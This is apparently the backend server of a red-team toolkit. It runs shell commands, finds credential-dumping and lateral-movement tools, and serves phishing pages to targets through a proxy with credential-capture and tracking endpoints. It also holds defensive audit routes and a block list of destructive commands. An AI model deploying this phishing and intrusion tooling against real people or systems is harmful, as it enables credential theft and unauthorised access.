#!/usr/bin/env python3
"""
404x9-evil-kit — Local Backend Server
by @xfraylin
"""

import subprocess
import threading
import queue
import json
import os
import signal
import time
import re
import logging
import uuid
import datetime
import urllib.request
import urllib.error
from http.server import HTTPServer, BaseHTTPRequestHandler
from flask import Flask, render_template, request, jsonify, Response, stream_with_context
from flask_cors import CORS
from modules.netexec_panel import (
    build_evil_winrm_launcher,
    build_netexec_command,
    discover_modules,
    parse_netexec_output,
)
from modules.mssql_panel import (
    build_query        as mssql_build_query,
    build_sqlcmd_cmd   as mssql_build_cmd,
    run_query_sync     as mssql_query_sync,
    check_sqlcmd_installed,
    check_odbc_drivers,
    check_tcp_port     as mssql_check_port,
    is_dangerous       as mssql_is_dangerous,
    validate_conn      as mssql_validate_conn,
    _mssql_env_path,
)
from modules.audit_panel import (
    build_posture, build_inventory, render_posture_html, diff_inventory,
    diff_reports,
)
from modules import (
    identity_audit, nmap_audit, graph_connect, m365_audit, audit_capabilities,
    report_formats, pdf_export,
)

try:
    from flask_sock import Sock
except Exception:
    Sock = None

# ── Silence Flask/Werkzeug access logs, keep errors ──────────────────────────
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

app = Flask(__name__)

# Local-first security posture (no login by design — the tool is single-user,
# local). CORS is limited to loopback origins instead of a wildcard, and the
# Host-header guard below rejects non-local Host values to block DNS-rebinding
# against the operator's browser. Public phishing/capture routes (reached by
# targets through the separate proxy) are exempt. Bind address defaults to
# loopback (see __main__); set X9_ALLOW_ANY_HOST=1 only when deliberately
# self-hosting on a routable address.
CORS(app, resources={r"/api/*": {"origins": [
    "http://localhost:5000", "http://127.0.0.1:5000",
]}})
sock = Sock(app) if Sock else None

_PUBLIC_PATH_PREFIXES = ('/p/', '/api/phish/capture', '/api/phish/px/',
                         '/api/phish/land/')
_ALLOWED_HOSTS = {'localhost', '127.0.0.1', '::1', ''}


@app.before_request
def _guard_host():
    """Reject non-local Host headers (anti DNS-rebinding), except public pages."""
    path = request.path or ''
    if any(path.startswith(p) for p in _PUBLIC_PATH_PREFIXES):
        return None
    if os.environ.get('X9_ALLOW_ANY_HOST') == '1':
        return None
    raw_host = request.host or ''
    if raw_host.startswith('['):                      # IPv6 literal [::1]:5000
        host = raw_host[1:raw_host.find(']')] if ']' in raw_host else raw_host
    else:
        host = raw_host.rsplit(':', 1)[0] if raw_host.count(':') == 1 else raw_host
    if host.lower() not in _ALLOWED_HOSTS:
        return jsonify({'error': 'Host no permitido (acceso solo local). '
                        'Usa X9_ALLOW_ANY_HOST=1 para exponer deliberadamente.'}), 403
    return None

active_procs = {}
proc_lock    = threading.Lock()
job_queues   = {}

# ── Impacket path resolver ────────────────────────────────────────────────────
IMPACKET_SEARCH_PATHS = [
    '/usr/bin', '/usr/local/bin', '/usr/share/doc/python3-impacket/examples',
    '/usr/share/impacket/scripts', '/opt/impacket/examples',
]
IMPACKET_TOOLS = ['psexec.py','wmiexec.py','smbexec.py','atexec.py',
                  'secretsdump.py','GetUserSPNs.py','GetNPUsers.py',
                  'ntlmrelayx.py','lookupsid.py','samrdump.py',
                  'dacledit.py','owneredit.py','getTGT.py','getST.py',
                  'ticketer.py','dcomexec.py']

def resolve_impacket(script):
    """Return absolute path for an impacket script or None."""
    # 1. Check PATH via which
    r = subprocess.run(['which', script], capture_output=True, text=True, timeout=3)
    if r.returncode == 0:
        return r.stdout.strip()
    # 2. Fallback to known dirs
    for d in IMPACKET_SEARCH_PATHS:
        p = os.path.join(d, script)
        if os.path.isfile(p):
            return p
    return None

_impacket_cache = {}
def get_impacket(script):
    if script not in _impacket_cache:
        _impacket_cache[script] = resolve_impacket(script)
    return _impacket_cache[script]

# ── JOHN format mapper ────────────────────────────────────────────────────────
JOHN_FORMAT_MAP = {
    'md5':    'raw-md5',
    'sha1':   'raw-sha1',
    'sha256': 'raw-sha256',
    'sha512': 'raw-sha512',
}
def john_format(fmt):
    return JOHN_FORMAT_MAP.get(fmt.lower(), fmt)

# ── Sanitiser ─────────────────────────────────────────────────────────────────
def sanitize_cmd(cmd):
    BLOCKED = [
        r'\brm\s+-rf\s+/',
        r'\bmkfs\b',
        r'\bdd\s+.*of=/dev/[sh]d',
        r'>\s*/dev/[sh]d',
        r'\bformat\b.*[cC]:\\\\',
    ]
    for pat in BLOCKED:
        if re.search(pat, cmd):
            return False, "Bloqueado: patrón de comando potencialmente destructivo."
    return True, ""

# ── Redirect sanitiser ──────────────────────────────────────────────────────────
def _safe_redirect(url, default='https://google.com'):
    """Only allow plain http(s) URLs; reflected into an inline <script>, so any
    quote/angle-bracket content would be an XSS sink."""
    url = (url or '').strip()
    if re.match(r'^https?://[^\s"\'<>]+$', url):
        return url
    return default

# ── Runner ────────────────────────────────────────────────────────────────────
def run_command(job_id, cmd, cwd=None, env_extra=None):
    q = queue.Queue()
    job_queues[job_id] = q

    def worker():
        env = os.environ.copy()
        env['TERM'] = 'xterm-256color'
        env['FORCE_COLOR'] = '1'
        # Always prepend the venv bin so pip-installed tools (ldeep, adidnsdump,
        # coercer, certipy, etc.) are found even if the server was started
        # without the venv activated.
        _venv_bin = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'venv', 'bin')
        env['PATH'] = _venv_bin + ':' + env.get('PATH', '/usr/local/bin:/usr/bin:/bin')
        if env_extra:
            env.update(env_extra)
        try:
            proc = subprocess.Popen(
                cmd, shell=True,
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                cwd=cwd, env=env, preexec_fn=os.setsid,
                bufsize=1, universal_newlines=True
            )
            with proc_lock:
                active_procs[job_id] = proc
            q.put({'type': 'start', 'pid': proc.pid, 'cmd': cmd})
            for line in iter(proc.stdout.readline, ''):
                q.put({'type': 'output', 'data': line})
            proc.stdout.close()
            proc.wait()
            q.put({'type': 'done', 'code': proc.returncode})
        except Exception as e:
            q.put({'type': 'error', 'data': str(e)})
            q.put({'type': 'done', 'code': -1})
        finally:
            with proc_lock:
                active_procs.pop(job_id, None)
            # Reap the queue even if no client ever attached to the stream,
            # so finished jobs don't accumulate in memory indefinitely.
            threading.Timer(300, lambda: job_queues.pop(job_id, None)).start()

    threading.Thread(target=worker, daemon=True).start()
    return q

# ── Routes ────────────────────────────────────────────────────────────────────
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/api/run', methods=['POST'])
def api_run():
    data  = request.json or {}
    cmd   = data.get('cmd', '').strip()
    cwd   = data.get('cwd', '/tmp')
    if not cmd:
        return jsonify({'error': 'No command provided'}), 400
    ok, reason = sanitize_cmd(cmd)
    if not ok:
        return jsonify({'error': reason}), 403
    job_id = f"job_{int(time.time()*1000)}_{os.getpid()}"
    run_command(job_id, cmd, cwd=cwd)
    return jsonify({'job_id': job_id})

@app.route('/api/stream/<job_id>')
def api_stream(job_id):
    def generate():
        q = job_queues.get(job_id)
        if not q:
            time.sleep(0.15)
            q = job_queues.get(job_id)
        if not q:
            yield f"data: {json.dumps({'type':'error','data':'Job not found'})}\n\n"
            return
        while True:
            try:
                msg = q.get(timeout=30)
                yield f"data: {json.dumps(msg)}\n\n"
                if msg.get('type') == 'done':
                    job_queues.pop(job_id, None)
                    break
            except queue.Empty:
                yield f"data: {json.dumps({'type':'keepalive'})}\n\n"
    return Response(
        stream_with_context(generate()),
        mimetype='text/event-stream',
        headers={'Cache-Control':'no-cache','X-Accel-Buffering':'no'}
    )

@app.route('/api/kill/<job_id>', methods=['POST'])
def api_kill(job_id):
    with proc_lock:
        proc = active_procs.get(job_id)
    if proc:
        try:
            pgid = os.getpgid(proc.pid)
            # SIGTERM first, then SIGKILL to handle sudo'd processes
            try: os.killpg(pgid, signal.SIGTERM)
            except OSError: pass
            time.sleep(0.3)
            try: os.killpg(pgid, signal.SIGKILL)
            except OSError: pass
            # also terminate the proc object itself
            try: proc.terminate()
            except Exception: pass
            try: proc.kill()
            except Exception: pass
            return jsonify({'status': 'killed'})
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    return jsonify({'error': 'Process not found'}), 404

@app.route('/api/jobs')
def api_jobs():
    with proc_lock:
        return jsonify({'active': list(active_procs.keys())})

# ── NetExec / NXC backend ────────────────────────────────────────────────────
@app.route('/api/netexec/modules')
def api_netexec_modules():
    refresh = request.args.get('refresh') in ('1', 'true', 'yes')
    return jsonify(discover_modules(refresh=refresh))

@app.route('/api/netexec/build', methods=['POST'])
def api_netexec_build():
    data = request.json or {}
    try:
        cmd, argv = build_netexec_command(data)
        evil = build_evil_winrm_launcher(data) if (data.get('protocol') == 'winrm') else ''
        return jsonify({'ok': True, 'cmd': cmd, 'argv': argv, 'evil_winrm': evil})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 400

@app.route('/api/netexec/run', methods=['POST'])
def api_netexec_run():
    data = request.json or {}
    try:
        cmd, argv = build_netexec_command(data)
    except Exception as e:
        return jsonify({'error': str(e)}), 400
    ok, reason = sanitize_cmd(cmd)
    if not ok:
        return jsonify({'error': reason}), 403
    job_id = f"nxc_{int(time.time()*1000)}_{os.getpid()}"
    run_command(job_id, cmd, cwd=data.get('cwd', '/tmp'))
    return jsonify({'job_id': job_id, 'cmd': cmd, 'argv': argv})

@app.route('/api/netexec/parse', methods=['POST'])
def api_netexec_parse():
    raw = (request.json or {}).get('raw', '')
    try:
        return jsonify({'ok': True, 'parsed': parse_netexec_output(raw)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500

@app.route('/api/netexec/logs/save', methods=['POST'])
def api_netexec_logs_save():
    data = request.json or {}
    raw  = data.get('raw', '')
    path = data.get('path') or f"/tmp/nxc_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
    if not os.path.abspath(path).startswith('/tmp/'):
        return jsonify({'error': 'NetExec logs are restricted to /tmp'}), 400
    try:
        with open(path, 'w', encoding='utf-8', errors='replace') as fh:
            fh.write(raw)
            if raw and not raw.endswith('\n'):
                fh.write('\n')
        return jsonify({'ok': True, 'path': path, 'size': os.path.getsize(path)})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

if sock:
    @sock.route('/api/netexec/ws/<job_id>')
    def api_netexec_ws(ws, job_id):
        q = job_queues.get(job_id)
        if not q:
            time.sleep(0.15)
            q = job_queues.get(job_id)
        if not q:
            ws.send(json.dumps({'type': 'error', 'data': 'Job not found'}))
            return
        while True:
            try:
                msg = q.get(timeout=30)
                ws.send(json.dumps(msg))
                if msg.get('type') == 'done':
                    break
            except queue.Empty:
                ws.send(json.dumps({'type': 'keepalive'}))

# ── Public-service proxy ──────────────────────────────────────────────────────
# Architecture: admin panel stays on :5000 (private).
# Each deployed service gets an isolated proxy on a chosen port (default 8080)
# that only forwards the specific page path and its capture endpoints.
# Tunnels point to the proxy port, never to :5000.
#
# Allowed through proxy:
#   /p/<page_id>          — the deployed phishing page
#   /api/phish/capture    — form/JS payload data collection
#   /api/phish/px/<id>    — pixel tracker
#   /api/phish/land/<id>  — landing tracker
#
# Everything else (admin panel, API routes, other pages) → 403.

_pub_proxies     = {}   # port → {'srv': HTTPServer, 'page_id': str}
_pub_proxy_lock  = threading.Lock()

def _make_proxy_handler(page_id):
    """Return a request handler class locked to a specific page_id."""
    allowed_exact  = ('/api/phish/capture',)
    allowed_prefix = (f'/p/{page_id}', f'/api/phish/px/', f'/api/phish/land/')

    class Handler(BaseHTTPRequestHandler):
        def _allowed(self):
            p = self.path.split('?')[0]
            return p in allowed_exact or any(p.startswith(a) for a in allowed_prefix)

        def _forward(self):
            if not self._allowed():
                self.send_response(403)
                self.send_header('Content-Type', 'text/plain; charset=utf-8')
                self.end_headers()
                self.wfile.write(b'403 Forbidden')
                return
            try:
                length = int(self.headers.get('Content-Length', 0))
                body   = self.rfile.read(length) if length > 0 else None
                skip_req = {'host', 'connection', 'transfer-encoding'}
                hdrs  = {k: v for k, v in self.headers.items()
                         if k.lower() not in skip_req}
                req = urllib.request.Request(
                    f'http://127.0.0.1:5000{self.path}',
                    data=body, headers=hdrs, method=self.command
                )
                with urllib.request.urlopen(req, timeout=30) as resp:
                    self.send_response(resp.status)
                    skip_resp = {'transfer-encoding', 'connection'}
                    for k, v in resp.headers.items():
                        if k.lower() not in skip_resp:
                            self.send_header(k, v)
                    self.end_headers()
                    self.wfile.write(resp.read())
            except urllib.error.HTTPError as e:
                self.send_response(e.code)
                self.end_headers()
                try: self.wfile.write(e.read())
                except Exception: pass
            except Exception as ex:
                self.send_response(502)
                self.end_headers()
                self.wfile.write(f'Proxy error: {ex}'.encode())

        do_GET = do_POST = _forward
        def log_message(self, *a): pass

    return Handler

@app.route('/api/public/start', methods=['POST'])
def api_public_start():
    data    = request.json or {}
    port    = int(data.get('port', 8080))
    page_id = data.get('page_id', '')
    with _pub_proxy_lock:
        # Stop existing proxy on this port if any
        existing = _pub_proxies.get(port)
        if existing:
            existing['srv'].shutdown()
            del _pub_proxies[port]
        if not page_id:
            return jsonify({'error': 'page_id required'}), 400
        try:
            handler = _make_proxy_handler(page_id)
            srv = HTTPServer(('0.0.0.0', port), handler)
            _pub_proxies[port] = {'srv': srv, 'page_id': page_id}
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            return jsonify({'ok': True, 'port': port, 'page_id': page_id})
        except Exception as e:
            return jsonify({'error': str(e)}), 500

@app.route('/api/public/stop', methods=['POST'])
def api_public_stop():
    data = request.json or {}
    port = data.get('port')
    with _pub_proxy_lock:
        if port:
            entry = _pub_proxies.pop(int(port), None)
            if entry: entry['srv'].shutdown()
        else:
            # Stop all
            for entry in list(_pub_proxies.values()):
                entry['srv'].shutdown()
            _pub_proxies.clear()
    return jsonify({'ok': True})

@app.route('/api/public/status')
def api_public_status():
    with _pub_proxy_lock:
        services = [{'port': p, 'page_id': v['page_id']}
                    for p, v in _pub_proxies.items()]
    return jsonify({'running': len(services) > 0, 'services': services})

@app.route('/api/is_root')
def api_is_root():
    return jsonify({'root': os.getuid() == 0})

@app.route('/api/check', methods=['POST'])
def api_check():
    tool = (request.json or {}).get('tool', '').split()[0]
    try:
        r = subprocess.run(['which', tool], capture_output=True, text=True, timeout=3)
        found = r.returncode == 0
        return jsonify({'tool': tool, 'found': found, 'path': r.stdout.strip() if found else ''})
    except Exception as e:
        return jsonify({'tool': tool, 'found': False, 'error': str(e)})

@app.route('/api/adcs/check', methods=['GET'])
def api_adcs_check():
    """Check certipy-ad installation and return version."""
    import re as _re
    which_r = subprocess.run(['which', 'certipy'], capture_output=True, text=True, timeout=3)
    found   = which_r.returncode == 0
    version = None
    if found:
        pip_r = subprocess.run(['pip3', 'show', 'certipy-ad'],
                               capture_output=True, text=True, timeout=5)
        if pip_r.returncode == 0:
            m = _re.search(r'Version:\s*(\S+)', pip_r.stdout)
            version = m.group(1) if m else None
    return jsonify({'found': found, 'version': version,
                    'path': which_r.stdout.strip() if found else ''})

@app.route('/api/resolve/impacket', methods=['POST'])
def api_resolve_impacket():
    """Resolve real paths for impacket scripts."""
    scripts = (request.json or {}).get('scripts', IMPACKET_TOOLS)
    result  = {}
    for s in scripts:
        p = get_impacket(s)
        result[s] = {'path': p, 'found': p is not None}
    return jsonify(result)

@app.route('/api/john/format', methods=['POST'])
def api_john_format():
    fmt = (request.json or {}).get('format', '')
    return jsonify({'mapped': john_format(fmt)})

@app.route('/api/validate/file', methods=['POST'])
def api_validate_file():
    path = (request.json or {}).get('path', '')
    exists = os.path.isfile(path)
    return jsonify({'path': path, 'exists': exists,
                    'size': os.path.getsize(path) if exists else 0})

@app.route('/api/read/file', methods=['POST'])
def api_read_file():
    """Read a local text file (max 4 MB). Used to load certipy JSON output."""
    data     = request.json or {}
    path     = data.get('path', '')
    max_size = 4 * 1024 * 1024
    if not path or '..' in path or not path.startswith('/'):
        return jsonify({'error': 'Invalid path'}), 400
    try:
        if not os.path.isfile(path):
            return jsonify({'error': 'not_found'}), 404
        size = os.path.getsize(path)
        if size > max_size:
            return jsonify({'error': f'too_large ({size} bytes)'}), 413
        with open(path, 'r', encoding='utf-8', errors='replace') as fh:
            content = fh.read()
        return jsonify({'path': path, 'content': content, 'size': size})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/tools/find-script', methods=['POST'])
def api_find_script():
    """Search for a script file inside a directory tree (post-install path discovery)."""
    data      = request.json or {}
    directory = data.get('directory', '')
    name      = data.get('name', '')
    if not name or not directory or '..' in directory or not directory.startswith('/'):
        return jsonify({'found': False, 'path': '', 'all': []})
    try:
        r = subprocess.run(
            ['find', directory, '-maxdepth', '4', '-name', name, '-type', 'f'],
            capture_output=True, text=True, timeout=5
        )
        paths = [p.strip() for p in r.stdout.strip().split('\n') if p.strip()]
        return jsonify({'found': bool(paths), 'path': paths[0] if paths else '', 'all': paths})
    except Exception as e:
        return jsonify({'found': False, 'path': '', 'error': str(e)})

@app.route('/api/tools/status')
def api_tools_status():
    tools = [
        'nmap','gobuster','ffuf','sqlmap','hydra','john','hashcat',
        'msfvenom','msfconsole','searchsploit','wpscan','nikto',
        'subfinder','amass','whatweb','wafw00f','curl','wget',
        'crackmapexec','netexec','nxc','smbmap','smbclient','rpcclient',
        'enum4linux-ng','ldapdomaindump','ldapsearch',
        'kerbrute','bloodhound-python','responder','mitm6',
        'airmon-ng','airodump-ng','aireplay-ng','aircrack-ng',
        'impacket-psexec','evil-winrm','hashid','tcpdump',
        'medusa','wfuzz','dalfox','httpx','theharvester',
        'sherlock','holehe','dnsrecon','exiftool',
        'katana','nuclei',
        'certipy','bloodyad','pywhisker','coercer',
        'adidnsdump','windapsearch','ldeep',
    ]
    status = {}
    for t in tools:
        r = subprocess.run(['which', t], capture_output=True, text=True, timeout=2)
        status[t] = r.returncode == 0
    # also resolve impacket scripts
    for s in IMPACKET_TOOLS:
        status[s] = get_impacket(s) is not None
    return jsonify(status)


# ── Defensive audit / inventory / diagnostics (modules.audit_panel) ───────────
# These reuse the existing NetExec parser to turn collected output into a
# defensive hardening report and a consolidated, deduplicated asset inventory —
# read-only, no network/subprocess activity.
@app.route('/api/audit/posture', methods=['POST'])
def api_audit_posture():
    data   = request.json or {}
    parsed = data.get('parsed') or parse_netexec_output(data.get('raw', ''))
    try:
        report = build_posture(parsed)
        return jsonify({'ok': True, **report})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500


@app.route('/api/audit/inventory', methods=['POST'])
def api_audit_inventory():
    data = request.json or {}
    if data.get('runs'):
        runs = data['runs']
    else:
        raws = data.get('raws') or ([data['raw']] if data.get('raw') else [])
        runs = [parse_netexec_output(r) for r in raws]
    try:
        return jsonify({'ok': True, **build_inventory(runs)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500


@app.route('/api/audit/report', methods=['POST'])
def api_audit_report():
    data   = request.json or {}
    parsed = data.get('parsed') or parse_netexec_output(data.get('raw', ''))
    report = build_posture(parsed)
    generated = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    html = render_posture_html(report, generated=generated)
    return Response(html, mimetype='text/html; charset=utf-8')


# ── Identity audit (AD / Entra ID / Entra DS / hybrid) ────────────────────────
def _identity_dataset(data):
    """Build a normalized dataset from a request body: {data}, {raw} JSON text,
    or {csv, kind}. Returns the normalized dict."""
    if data.get('csv') is not None:
        return identity_audit.load_csv(data.get('csv', ''), data.get('kind', 'users'))
    if data.get('data') is not None:
        return identity_audit.load_json(data['data'])
    return identity_audit.load_json(data.get('raw', '{}'))


@app.route('/api/identity/audit', methods=['POST'])
def api_identity_audit():
    data = request.json or {}
    try:
        dataset = _identity_dataset(data)
        return jsonify({'ok': True, **identity_audit.run_identity_audit(dataset)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 400


@app.route('/api/identity/report', methods=['POST'])
def api_identity_report():
    data = request.json or {}
    try:
        dataset = _identity_dataset(data)
    except Exception as e:
        return jsonify({'error': str(e)}), 400
    report = identity_audit.run_identity_audit(dataset)
    generated = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    return Response(identity_audit.render_identity_html(report, generated),
                    mimetype='text/html; charset=utf-8')


@app.route('/api/identity/scopes')
def api_identity_scopes():
    """Least-privilege, read-only Graph scopes the live collector needs."""
    return jsonify({'scopes': graph_connect.READ_ONLY_SCOPES,
                    'endpoints': sorted(graph_connect.GRAPH_ENDPOINTS.keys())})


@app.route('/api/identity/graph', methods=['POST'])
def api_identity_graph():
    """Authorized, read-only live pull from Microsoft Graph, then audit.

    The access token is used only for this request and is NEVER stored.
    Obtain it out-of-band (az CLI / Graph Explorer / device-code) with the
    read-only scopes from /api/identity/scopes.
    """
    data  = request.json or {}
    token = data.get('access_token') or data.get('token') or ''
    if not token:
        return jsonify({'ok': False, 'error': 'access_token requerido '
                        '(solo lectura; no se almacena).'}), 400
    try:
        bundle = graph_connect.fetch_bundle(token, timeout=int(data.get('timeout', 30)))
        token = ''  # drop reference promptly
        dataset = identity_audit.normalize_graph(bundle)
        report = identity_audit.run_identity_audit(dataset)
        report['graph_errors'] = bundle.get('_errors', {})
        return jsonify({'ok': True, **report})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 502


# ── Nmap defensive audit ──────────────────────────────────────────────────────
@app.route('/api/nmap/audit', methods=['POST'])
def api_nmap_audit():
    raw = (request.json or {}).get('raw', '')
    try:
        return jsonify({'ok': True, **nmap_audit.audit_nmap(raw)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500


# ── Inventory diff (two sweeps) ───────────────────────────────────────────────
@app.route('/api/audit/diff', methods=['POST'])
def api_audit_diff():
    data = request.json or {}
    try:
        if data.get('old') is not None and data.get('new') is not None:
            old_inv, new_inv = data['old'], data['new']
        else:
            old_inv = build_inventory([parse_netexec_output(r)
                                       for r in (data.get('old_raws') or [])])
            new_inv = build_inventory([parse_netexec_output(r)
                                       for r in (data.get('new_raws') or [])])
        return jsonify({'ok': True, **diff_inventory(old_inv, new_inv)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 400


# ── Exports (JSON / CSV) for audit artefacts ──────────────────────────────────
def _findings_csv(findings):
    import csv, io
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(['id', 'severity', 'scope', 'category', 'title',
                'affected', 'remediation', 'cis', 'license', 'frameworks'])
    for f in findings:
        w.writerow([
            f.get('id', ''), f.get('severity', ''), f.get('scope', ''),
            f.get('category', ''), f.get('title', ''),
            '; '.join(f.get('affected', f.get('hosts', [])) or []),
            f.get('remediation', ''), f.get('cis', ''), f.get('license', ''),
            '; '.join(f.get('frameworks', []) or []),
        ])
    return buf.getvalue()


@app.route('/api/audit/export', methods=['POST'])
def api_audit_export():
    data = request.json or {}
    fmt  = (data.get('format') or 'json').lower()
    payload = data.get('payload') or {}
    ts = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
    kind = (data.get('kind') or 'audit')
    if fmt == 'csv':
        findings = payload.get('findings', [])
        body = _findings_csv(findings)
        return Response(body, mimetype='text/csv', headers={
            'Content-Disposition': f'attachment; filename="{kind}_{ts}.csv"'})
    if fmt == 'sarif':
        doc = report_formats.to_sarif(payload)
        return Response(json.dumps(doc, indent=2, default=str),
                        mimetype='application/sarif+json', headers={
                            'Content-Disposition': f'attachment; filename="{kind}_{ts}.sarif"'})
    if fmt == 'oscal':
        doc = report_formats.to_oscal(payload, title=f'{kind} assessment results')
        return Response(json.dumps(doc, indent=2, default=str),
                        mimetype='application/json', headers={
                            'Content-Disposition': f'attachment; filename="{kind}_{ts}.oscal.json"'})
    return Response(json.dumps(payload, indent=2, default=str),
                    mimetype='application/json', headers={
                        'Content-Disposition': f'attachment; filename="{kind}_{ts}.json"'})


# ── Microsoft 365 workload audit (Intune / Defender / Purview / Exchange) ─────
@app.route('/api/m365/audit', methods=['POST'])
def api_m365_audit():
    data = request.json or {}
    try:
        ds = m365_audit.load_json(data.get('data', data.get('raw', '{}')))
        return jsonify({'ok': True, **m365_audit.run_m365_audit(ds)})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 400


@app.route('/api/m365/report', methods=['POST'])
def api_m365_report():
    data = request.json or {}
    try:
        ds = m365_audit.load_json(data.get('data', data.get('raw', '{}')))
    except Exception as e:
        return jsonify({'error': str(e)}), 400
    rep = m365_audit.run_m365_audit(ds)
    gen = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    return Response(m365_audit.render_m365_html(rep, gen),
                    mimetype='text/html; charset=utf-8')


@app.route('/api/defense/capabilities')
def api_defense_capabilities():
    """License/permission matrix so the UI can flag what a tenant can run."""
    return jsonify({'ok': True,
                    'capabilities': audit_capabilities.capability_matrix()})


# ── Historical comparison & snapshot store (findings only — no secrets) ───────
_audits_lock = threading.Lock()


def _audits_path():
    return os.path.join(_DATA_DIR, 'audits.json')


def _load_audits():
    try:
        with open(_audits_path(), 'r', encoding='utf-8') as f:
            return json.load(f)
    except Exception:
        return {}


def _slim_report(report):
    """Keep only non-sensitive audit output for a baseline snapshot."""
    report = report or {}
    return {
        'findings': report.get('findings', []),
        'summary': report.get('summary', {}),
        'by_scope': report.get('by_scope', {}),
        'coverage': report.get('coverage', []),
        'score': report.get('score'),
        'source': report.get('source', ''),
    }


@app.route('/api/audit/snapshots', methods=['GET'])
def api_audit_snapshots():
    with _audits_lock:
        d = _load_audits()
    items = [{'id': k, 'ts': v.get('ts'), 'kind': v.get('kind'),
              'label': v.get('label'), 'score': (v.get('report') or {}).get('score')}
             for k, v in d.items()]
    items.sort(key=lambda x: x.get('ts') or '', reverse=True)
    return jsonify({'ok': True, 'snapshots': items})


@app.route('/api/audit/snapshots', methods=['POST'])
def api_audit_snapshot_save():
    data = request.json or {}
    sid  = uuid.uuid4().hex[:8]
    entry = {
        'id':     sid,
        'ts':     datetime.datetime.now().isoformat(),
        'kind':   str(data.get('kind', 'audit'))[:40],
        'label':  str(data.get('label', ''))[:120],
        'report': _slim_report(data.get('report') or {}),
    }
    with _audits_lock:
        d = _load_audits()
        d[sid] = entry
        _atomic_json_dump(_audits_path(), d)
    return jsonify({'ok': True, 'id': sid})


@app.route('/api/audit/snapshot/<sid>', methods=['GET'])
def api_audit_snapshot_get(sid):
    with _audits_lock:
        entry = _load_audits().get(sid)
    if not entry:
        return jsonify({'error': 'not found'}), 404
    return jsonify({'ok': True, 'snapshot': entry})


@app.route('/api/audit/snapshot/<sid>', methods=['DELETE'])
def api_audit_snapshot_delete(sid):
    with _audits_lock:
        d = _load_audits()
        d.pop(sid, None)
        _atomic_json_dump(_audits_path(), d)
    return jsonify({'ok': True})


@app.route('/api/audit/diff-reports', methods=['POST'])
def api_audit_diff_reports():
    data = request.json or {}
    old, new = data.get('old'), data.get('new')
    if isinstance(old, str) or isinstance(new, str):
        with _audits_lock:
            store = _load_audits()
        if isinstance(old, str):
            old = (store.get(old) or {}).get('report', {})
        if isinstance(new, str):
            new = (store.get(new) or {}).get('report', {})
    return jsonify({'ok': True, **diff_reports(old or {}, new or {})})


# ── Professional report export (PDF / DOCX) ──────────────────────────────────
# PDF uses WeasyPrint for full HTML/CSS fidelity when its native libraries are
# present, and falls back to the pure-Python fpdf2 renderer (modules.pdf_export)
# so PDF export works on any host (Windows / Linux without GTK). Pass `report`
# (structured findings) so the fallback can render; `html` enables WeasyPrint.
@app.route('/api/report/pdf', methods=['POST'])
def api_report_pdf():
    data   = request.json or {}
    html   = data.get('html', '')
    report = data.get('report') or {}
    title  = str(data.get('title', 'DEFENSE REPORT'))[:120]
    if not html and not report:
        return jsonify({'error': 'html o report requerido'}), 400
    engine = 'weasyprint'
    pdf = None
    if html:
        try:
            from weasyprint import HTML
            pdf = HTML(string=html, base_url=None).write_pdf()
        except Exception:
            pdf = None  # fall back to fpdf2 below (missing GTK libs, etc.)
    if pdf is None:
        try:
            gen = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            pdf = pdf_export.report_to_pdf(title, report, meta=gen)
            engine = 'fpdf2'
        except ImportError:
            return jsonify({'error': 'Sin motor PDF: instala weasyprint o fpdf2.'}), 500
        except Exception as e:
            return jsonify({'error': str(e)}), 500
    return Response(pdf, mimetype='application/pdf', headers={
        'Content-Disposition': 'attachment; filename="defense_report.pdf"',
        'X-PDF-Engine': engine})


@app.route('/api/report/docx', methods=['POST'])
def api_report_docx():
    data  = request.json or {}
    html  = data.get('html', '')
    title = str(data.get('title', 'DEFENSE REPORT'))[:120]
    if not html:
        return jsonify({'error': 'html requerido'}), 400
    try:
        from docx import Document
        import io as _io
        body = re.sub(r'<style[^>]*>.*?</style>', '', html, flags=re.S | re.I)
        body = re.sub(r'<script[^>]*>.*?</script>', '', body, flags=re.S | re.I)
        doc = Document()
        doc.add_heading(title, 0)
        _DocxHtmlWriter(doc, pt=9).feed(body)
        buf = _io.BytesIO()
        doc.save(buf)
        buf.seek(0)
        return Response(buf.read(), mimetype='application/vnd.openxmlformats-'
                        'officedocument.wordprocessingml.document', headers={
                            'Content-Disposition': 'attachment; filename="defense_report.docx"'})
    except ImportError:
        return jsonify({'error': 'python-docx no instalado. pip install python-docx'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/diagnostics')
def api_diagnostics():
    """Environment self-check: Python version, venv, privileges, writability."""
    import platform, sys, shutil
    venv_bin = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'venv', 'bin')
    try:
        du = shutil.disk_usage(_DATA_DIR)
        free_gb = round(du.free / (1024 ** 3), 1)
    except Exception:
        free_gb = None
    return jsonify({
        'ok':               True,
        'python':           sys.version.split()[0],
        'python_ok':        sys.version_info[:2] >= (3, 9),
        'platform':         platform.platform(),
        'is_root':          hasattr(os, 'getuid') and os.getuid() == 0,
        'venv_present':     os.path.isdir(venv_bin),
        'data_dir_writable': os.access(_DATA_DIR, os.W_OK),
